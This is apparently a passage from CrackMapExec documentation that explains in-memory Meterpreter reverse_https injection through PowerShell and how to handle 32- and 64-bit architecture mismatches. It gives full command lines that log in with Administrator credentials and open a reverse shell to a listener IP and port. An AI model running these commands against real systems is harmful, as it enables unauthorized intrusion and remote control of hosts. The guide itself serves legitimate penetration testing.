#Meterpreter Injection
CrackMapExec automates in-memory Meterpreter injection using PowerShell: in the following example we're injecting a Meterpreter ```reverse_https``` payload, using the ```--met-options``` flag we specify the listeners IP and port:

```
sudo python crackmapexec.py 172.16.112.130 -u Administrator -p P@ssw0rd --inject met_reverse_https --met-options 172.16.112.1 9000
```
#Dealing with System Architectures (Important! Please read!)
CrakMapExec (or the underlying PowerSploit ```Invoke-Shellcode``` script for that matter) has no way of detecting if the architecture of the PowerShell process and payload you're injecting match.
By default, on a x64 Windows system a x64 PowerShell process is created which will crash if you inject x32 shellcode and vice-versa. Unless you're injecting x64 shellcode, you should always use the ```--force-ps32``` flag when targeting a 64-bit OS to create a x32 PowerShell process.

Example:
```
sudo python crackmapexec.py 172.16.112.130 -u Administrator -p P@ssw0rd --force-ps32 --inject met_reverse_https --met-options 172.16.112.1 9000
```
